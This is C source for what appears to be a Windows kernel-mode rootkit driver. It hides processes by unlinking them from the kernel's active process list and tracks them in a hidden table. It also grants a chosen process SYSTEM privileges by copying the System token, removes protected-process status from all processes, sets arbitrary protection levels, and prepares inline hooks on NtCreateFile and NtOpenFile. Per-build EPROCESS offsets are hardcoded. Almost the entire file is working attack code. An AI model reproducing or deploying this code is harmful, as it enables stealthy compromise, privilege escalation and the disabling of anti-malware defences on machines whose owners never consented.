#include "header.h"

protection_level global_protection_levels = {
    .PS_PROTECTED_SYSTEM = 0x72,
    .PS_PROTECTED_WINTCB = 0x62,
    .PS_PROTECTED_WINDOWS = 0x52,
    .PS_PROTECTED_AUTHENTICODE = 0x12,
    .PS_PROTECTED_WINTCB_LIGHT = 0x61,
    .PS_PROTECTED_WINDOWS_LIGHT = 0x51,
    .PS_PROTECTED_LSA_LIGHT = 0x41,
    .PS_PROTECTED_ANTIMALWARE_LIGHT = 0x31,
    .PS_PROTECTED_AUTHENTICODE_LIGHT = 0x11 };

//void IRP_MJCreate() { DbgPrint("IRP_CREATED\n"); }
//
//void IRP_MJClose() { DbgPrint("IRP_CLOSED"); }

// Function to safely retrieve process name
NTSTATUS GetProcessNameSafe(PEPROCESS Process, PUNICODE_STRING* ProcessName) {
    // SeLocateProcessImageName is documented and handles the EPROCESS structure safely
    return SeLocateProcessImageName(Process, ProcessName);
}

// Add this declaration near the top of Entry.c (outside of any functions)
extern HANDLE PsGetProcessInheritedFromUniqueProcessId(PEPROCESS Process);


NTSTATUS IRP_MJCreate(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    DbgPrint("IRP_CREATED\n");
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

NTSTATUS IRP_MJClose(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    DbgPrint("IRP_CLOSED\n");
    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}


NTSTATUS UnprotectAllProcesses() {
    PVOID process = NULL;
    PLIST_ENTRY plist;
    NTSTATUS status = STATUS_UNSUCCESSFUL;
    NTSTATUS ret;

    ret = PsLookupProcessByProcessId((HANDLE)4, (PEPROCESS*)&process);

    if (!NT_SUCCESS(ret)) {

        if (ret == STATUS_INVALID_PARAMETER) {
            DbgPrint("the process ID was not found.");
        }

        if (ret == STATUS_INVALID_CID) {
            DbgPrint("the specified client ID is not valid.");
        }

        status = ret;
    }

    __try {
        plist = (PLIST_ENTRY)((char*)process + eoffsets.ActiveProcessLinks_offset);

        while (plist->Flink != (PLIST_ENTRY)((char*)process +
            eoffsets.ActiveProcessLinks_offset)) {

            DbgPrint("Blink: %p, Flink: %p\n", plist->Blink, plist->Flink);

            ULONG_PTR EProtectionLevel = (ULONG_PTR)plist->Flink -
                eoffsets.ActiveProcessLinks_offset +
                eoffsets.protection_offset;

            *(BYTE*)EProtectionLevel = (BYTE)0;

            plist = plist->Flink;
        }

        status = STATUS_SUCCESS;
    }
    __finally {
        ObDereferenceObject(process);
        return (status);
    }
}


NTSTATUS HideProcessBack(int pid) {
    PEPROCESS process = NULL;
    NTSTATUS status = STATUS_UNSUCCESSFUL;
    BOOLEAN lockAcquired = FALSE;
    PLIST_ENTRY plist;
    PUNICODE_STRING imagePathName = NULL;

    // Outer try-except to catch execution exceptions safely
    __try {
        // Inner try-finally to guarantee cleanup of locks and object references
        __try {
            // Look up the process object safely
            NTSTATUS ret = PsLookupProcessByProcessId((HANDLE)pid, &process);

            if (ret != STATUS_SUCCESS) {
                if (ret == STATUS_INVALID_PARAMETER) {
                    DbgPrint("The process ID was not found.\n");
                }
                else if (ret == STATUS_INVALID_CID) {
                    DbgPrint("The specified client ID is not valid.\n");
                }
                status = ret;
                __leave;
            }

            // Calculate offset to ActiveProcessLinks
            plist = (PLIST_ENTRY)((char*)process + eoffsets.ActiveProcessLinks_offset);

            // Acquire lock
            ExAcquirePushLockExclusive(&pLock);
            lockAcquired = TRUE;

            // Verify if already hidden
            if (plist->Flink == plist || plist->Blink == plist) {
                DbgPrint("Already Hidden\n");
                __leave;
            }

            // Validate list integrity
            if (plist->Flink->Blink != plist || plist->Blink->Flink != plist) {
                DbgPrint("Error: Inconsistent Flink and Blink pointers.\n");
                __leave;
            }

            // Unlink process cleanly
            RemoveEntryList(plist);
            InitializeListHead(plist);

            // Safely fetch and print the process name using SeLocateProcessImageName
            if (NT_SUCCESS(GetProcessNameSafe(process, &imagePathName))) {
                DbgPrint("Process '%wZ' is now hidden\n", imagePathName);
                ExFreePool(imagePathName);
            }
            else {
                DbgPrint("Process hidden, but failed to retrieve its name safely.\n");
            }

            status = STATUS_SUCCESS;
        }
        __finally {
            // This code is guaranteed to run whenever execution exits the inner block
            if (lockAcquired) {
                ExReleasePushLockExclusive(&pLock);
            }
            if (process) {
                ObDereferenceObject(process);
            }
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        DbgPrint("An exception occurred while hiding the process.\n");
        status = GetExceptionCode();
    }

    return status;
}
NTSTATUS HideProcess(int pid) {
    PEPROCESS process = NULL;
    NTSTATUS status = STATUS_UNSUCCESSFUL;
    BOOLEAN lockAcquired = FALSE;
    PLIST_ENTRY plist;
    PUNICODE_STRING imagePathName = NULL;

    // Outer try-except to catch execution exceptions safely
    __try {
        // Inner try-finally to guarantee cleanup of locks and object references
        __try {
            // Look up the process object safely
            NTSTATUS ret = PsLookupProcessByProcessId((HANDLE)pid, &process);

            if (ret != STATUS_SUCCESS) {
                if (ret == STATUS_INVALID_PARAMETER) {
                    DbgPrint("The process ID was not found.\n");
                }
                else if (ret == STATUS_INVALID_CID) {
                    DbgPrint("The specified client ID is not valid.\n");
                }
                status = ret;
                __leave;
            }

            // Calculate offset to ActiveProcessLinks
            plist = (PLIST_ENTRY)((char*)process + eoffsets.ActiveProcessLinks_offset);

            // Acquire lock
            ExAcquirePushLockExclusive(&pLock);
            lockAcquired = TRUE;

            // Verify if already hidden
            if (plist->Flink == plist || plist->Blink == plist) {
                DbgPrint("Already Hidden\n");
                __leave;
            }

            // Validate list integrity
            if (plist->Flink->Blink != plist || plist->Blink->Flink != plist) {
                DbgPrint("Error: Inconsistent Flink and Blink pointers.\n");
                __leave;
            }

            // Unlink process cleanly
            RemoveEntryList(plist);
            InitializeListHead(plist);

            // Safely fetch and print the process name using SeLocateProcessImageName
            if (NT_SUCCESS(GetProcessNameSafe(process, &imagePathName))) {

                // ==================================================================
                // REGISTRATION: SAVE TO HIDDEN TRACKING TABLE
                // ==================================================================
                KIRQL oldIrql;
                KeAcquireSpinLock(&g_HiddenProcessLock, &oldIrql);

                for (int i = 0; i < MAX_HIDDEN_PROCESSES; i++) {
                    if (!g_HiddenProcesses[i].InUse) {
                        g_HiddenProcesses[i].Pid = (ULONG)pid;

                        // Query the native Parent PID from the target process object
                        g_HiddenProcesses[i].ParentPid = (ULONG)(ULONG_PTR)PsGetProcessInheritedFromUniqueProcessId(process);
                        g_HiddenProcesses[i].InUse = TRUE;

                        // Cleanly copy the extracted Unicode String image path into the fixed array footprint
                        if (imagePathName != NULL && imagePathName->Buffer != NULL) {
                            USHORT copyLen = imagePathName->Length / sizeof(wchar_t);
                            if (copyLen > (MAX_PATH - 1)) {
                                copyLen = MAX_PATH - 1;
                            }
                            wcsncpy(g_HiddenProcesses[i].ImagePath, imagePathName->Buffer, copyLen);
                            g_HiddenProcesses[i].ImagePath[copyLen] = L'\0'; // Hard Null-Terminator
                        }
                        else {
                            wcsncpy(g_HiddenProcesses[i].ImagePath, L"Unknown Path Name", MAX_PATH - 1);
                        }
                        break; // Vacant slot populated successfully
                    }
                }
                KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);

                ExFreePool(imagePathName);
            }
            else {

                // Fallback Tracking Allocation pass if GetProcessNameSafe fails
                KIRQL oldIrql;
                KeAcquireSpinLock(&g_HiddenProcessLock, &oldIrql);
                for (int i = 0; i < MAX_HIDDEN_PROCESSES; i++) {
                    if (!g_HiddenProcesses[i].InUse) {
                        g_HiddenProcesses[i].Pid = (ULONG)pid;
                        g_HiddenProcesses[i].ParentPid = (ULONG)(ULONG_PTR)PsGetProcessInheritedFromUniqueProcessId(process);
                        wcsncpy(g_HiddenProcesses[i].ImagePath, L"Retrieval Failure", MAX_PATH - 1);
                        g_HiddenProcesses[i].InUse = TRUE;
                        break;
                    }
                }
                KeReleaseSpinLock(&g_HiddenProcessLock, oldIrql);
            }

            status = STATUS_SUCCESS;
        }
        __finally {
            // This code is guaranteed to run whenever execution exits the inner block
            if (lockAcquired) {
                ExReleasePushLockExclusive(&pLock);
            }
            if (process) {
                ObDereferenceObject(process);
            }
        }
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        DbgPrint("An exception occurred while hiding the process.\n");
        status = GetExceptionCode();
    }

    return status;
}

NTSTATUS InitializeOffsets(Phooklist hooklist) {
    UNREFERENCED_PARAMETER(hooklist);
    RTL_OSVERSIONINFOW pversion;

    RtlGetVersion(&pversion);

    DbgPrint("Windows build %lu.\n", pversion.dwBuildNumber); // Added formatting newline tracking

    eoffsets.ActiveProcessLinks_offset = 0;
    eoffsets.Token_offset = 0;
    eoffsets.protection_offset = 0;

    // Initialize offsets based on the Windows build number
    if (pversion.dwBuildNumber >= 19041 && pversion.dwBuildNumber <= 19045) {
        eoffsets.ActiveProcessLinks_offset = 0x448;
        eoffsets.Token_offset = 0x4B8;
        eoffsets.protection_offset = 0x87A;
    }

    else if (pversion.dwBuildNumber == 18362 || pversion.dwBuildNumber == 17763) {
        eoffsets.ActiveProcessLinks_offset = 0x2F0;
        eoffsets.Token_offset = 0x360;
        eoffsets.protection_offset = 0x6FA;
    }

    else if (pversion.dwBuildNumber == 17134 || pversion.dwBuildNumber == 16299 ||
        pversion.dwBuildNumber == 150630) {
        eoffsets.ActiveProcessLinks_offset = 0x2E8;
        eoffsets.Token_offset = 0x358;
        eoffsets.protection_offset = 0x6CA;
    }

    else if (pversion.dwBuildNumber == 22631 || pversion.dwBuildNumber == 22621 ||
        pversion.dwBuildNumber == 22000) {
        eoffsets.ActiveProcessLinks_offset = 0x448;
        eoffsets.Token_offset = 0x4B8;
        eoffsets.protection_offset = 0x87A;
    }

    else if (pversion.dwBuildNumber >= 19041 && pversion.dwBuildNumber <= 19045) {
        eoffsets.ActiveProcessLinks_offset = 0x448;
        eoffsets.Token_offset = 0x4B8;
        eoffsets.protection_offset = 0x87A;
    }

    else if (pversion.dwBuildNumber == 26100) {
        eoffsets.ActiveProcessLinks_offset = 0x1d8;
        eoffsets.Token_offset = 0x248;
        eoffsets.protection_offset = 0x5fa;
    }
    else if (pversion.dwBuildNumber == 14393) {
        eoffsets.ActiveProcessLinks_offset = 0x2F0; // EPROCESS->ActiveProcessLinks
        eoffsets.Token_offset = 0x358;              // EPROCESS->Token
        eoffsets.protection_offset = 0x6C8;         // EPROCESS->Protection
    }

    if (eoffsets.ActiveProcessLinks_offset && eoffsets.Token_offset &&
        eoffsets.protection_offset) {
        xHooklist.check_off = 0;
        return (STATUS_SUCCESS);
    }

    DbgPrint(
        "Unsupported Windows build %lu. Driver will not function correctly.\n",
        pversion.dwBuildNumber);
    xHooklist.check_off = 1;
    return (STATUS_UNSUCCESSFUL);
}

NTSTATUS PrivilegeElevationForProcess(int pid) {
    PEPROCESS process = NULL;
    PEPROCESS systemProcess = NULL;
    PACCESS_TOKEN targetToken = NULL;
    PACCESS_TOKEN systemToken = NULL;
    NTSTATUS status = STATUS_UNSUCCESSFUL;
    PUNICODE_STRING imagePathName = NULL; // For holding the documented process name

    __try {
        // 1. Lookup the target process by PID
        status = PsLookupProcessByProcessId((HANDLE)pid, &process);
        if (status != STATUS_SUCCESS) {
            switch (status) {
            case STATUS_INVALID_PARAMETER:
                DbgPrint("The process ID was not found.\n");
                break;
            case STATUS_INVALID_CID:
                DbgPrint("The specified client ID is not valid.\n");
                break;
            default:
                DbgPrint("Unknown error occurred while looking up process ID.\n");
                break;
            }
            __leave;
        }

        // 2. Lookup the System process (PID 4)
        status = PsLookupProcessByProcessId((HANDLE)4, &systemProcess);
        if (status != STATUS_SUCCESS) {
            switch (status) {
            case STATUS_INVALID_PARAMETER:
                DbgPrint("System process ID was not found.\n");
                break;
            case STATUS_INVALID_CID:
                DbgPrint("The system ID is not valid.\n");
                break;
            default:
                DbgPrint("Unknown error occurred while looking up system process ID.\n");
                break;
            }
            __leave;
        }

        // FIX: Using . already-defined documented function instead of PsGetProcessImageFileName
        if (NT_SUCCESS(GetProcessNameSafe(process, &imagePathName))) {
            DbgPrint("Target process image name: %wZ\n", imagePathName); // Note: Changed to %wZ for UNICODE_STRING
        }
        else {
            DbgPrint("Target process found, but failed to retrieve its name safely.\n");
        }

        // 3. Reference primary tokens to track references cleanly
        targetToken = PsReferencePrimaryToken(process);
        if (!targetToken) {
            status = STATUS_UNSUCCESSFUL;
            __leave;
        }

        systemToken = PsReferencePrimaryToken(systemProcess);
        if (!systemToken) {
            status = STATUS_UNSUCCESSFUL;
            __leave;
        }

        // 4. Calculate exact token field pointers
        PACCESS_TOKEN* targetTokenField = (PACCESS_TOKEN*)((char*)process + eoffsets.Token_offset);
        PACCESS_TOKEN* systemTokenField = (PACCESS_TOKEN*)((char*)systemProcess + eoffsets.Token_offset);

        // 5. Perform the token replacement manipulation
        *targetTokenField = *systemTokenField;

        status = STATUS_SUCCESS;
    }
    __finally {
        // Critical Cleanup: Free the pool memory allocated by SeLocateProcessImageName
        if (imagePathName) {
            ExFreePool(imagePathName);
        }

        if (targetToken) {
            PsDereferencePrimaryToken(targetToken);
        }

        if (systemToken) {
            PsDereferencePrimaryToken(systemToken);
        }

        if (systemProcess) {
            ObDereferenceObject(systemProcess);
        }

        if (process) {
            ObDereferenceObject(process);
        }
    }

    return status;
}
NTSTATUS
ChangeProtectionLevel(PCR_SET_PROTECTION_LEVEL ProtectionLevel) {
    // FIX: Changed from PVOID to PEPROCESS to eliminate the pointer type mismatch
    PEPROCESS process = NULL;
    //PPS_PROTECTION Protection;

    NTSTATUS ret = PsLookupProcessByProcessId(ProtectionLevel->Process, &process);

    if (ret != STATUS_SUCCESS) {
        if (ret == STATUS_INVALID_PARAMETER) {
            DbgPrint("the process ID was not found.\n");
        }

        if (ret == STATUS_INVALID_CID) {
            DbgPrint("the specified client ID is not valid.\n");
        }

        return ret;
    }

    // Safely cast and locate the protection level field
    PPS_PROTECTION EProtectionLevel =
        (PPS_PROTECTION)((ULONG_PTR)process + eoffsets.protection_offset);

    // Apply the new protection structure values
    *EProtectionLevel = ProtectionLevel->Protection;

    // CRITICAL FIX: Dereference the object now that we are done modifying it
    if (process) {
        ObDereferenceObject(process);
    }

    return STATUS_SUCCESS;
}

NTSTATUS InitializeStructure(Phooklist hooklist_s) {
    if (!hooklist_s) {
        DbgPrint("%s", "invalid structure provided \n");
        return STATUS_INVALID_PARAMETER;
    }
    UNICODE_STRING NtCreateFile_STRING = RTL_CONSTANT_STRING(L"NtCreateFile");

    UNICODE_STRING NtOpenFile_STRING = RTL_CONSTANT_STRING(L"NtOpenFile");

    RtlInitUnicodeString(&hooklist_s->decoyFile,
        L"\\SystemRoot\\System32\\ntoskrnl.exe");

    hooklist_s->NtCreateFileAddress =
        MmGetSystemRoutineAddress(&NtCreateFile_STRING);

    if (!hooklist_s->NtCreateFileAddress) {
        DbgPrint("%s", "NtCreateFile NOT resolved\n");

        return STATUS_UNSUCCESSFUL;
    }

    memset(hooklist_s->NtCreateFilePatch, 0x0, 12);

    hooklist_s->NtCreateFilePatch[0] = 0x48;
    hooklist_s->NtCreateFilePatch[1] = 0xb8;

    hooklist_s->NtCreateFilePatch[10] = 0xff;
    hooklist_s->NtCreateFilePatch[11] = 0xe0;

    DbgPrint("NtCreateFile resolved\n");

    hooklist_s->NtOpenFileAddress = MmGetSystemRoutineAddress(&NtOpenFile_STRING);

    if (!hooklist_s->NtOpenFileAddress) {
        DbgPrint("%s", "NtOpenFile NOT resolved\n");

        return STATUS_UNSUCCESSFUL;
    }

    memset(hooklist_s->NtOpenFilePatch, 0x0, 12);

    hooklist_s->NtOpenFilePatch[0] = 0x48;
    hooklist_s->NtOpenFilePatch[1] = 0xb8;

    hooklist_s->NtOpenFilePatch[10] = 0xff;
    hooklist_s->NtOpenFilePatch[11] = 0xe0;

    DbgPrint("NtOpenFile resolved, now taking a copy before hook.. \n");

    memcpy(hooklist_s->NtCreateFileOrigin, hooklist_s->NtCreateFileAddress, 12);

    ExInitializePushLock(&pLock);

    return (0);
}
